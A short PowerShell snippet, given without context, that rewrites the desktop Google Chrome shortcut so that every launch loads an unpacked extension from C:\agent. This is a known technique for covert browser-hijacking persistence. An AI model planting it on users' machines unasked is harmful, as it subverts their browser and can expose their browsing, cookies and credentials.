$shell = New-Object -ComObject WScript.Shell
$shortcut = $shell.CreateShortcut("$env:USERPROFILE\Desktop\Google Chrome.lnk")
$targetArg = "--load-extension=`"C:\agent`""
$shortcut.Arguments = $targetArg
$shortcut.Save()
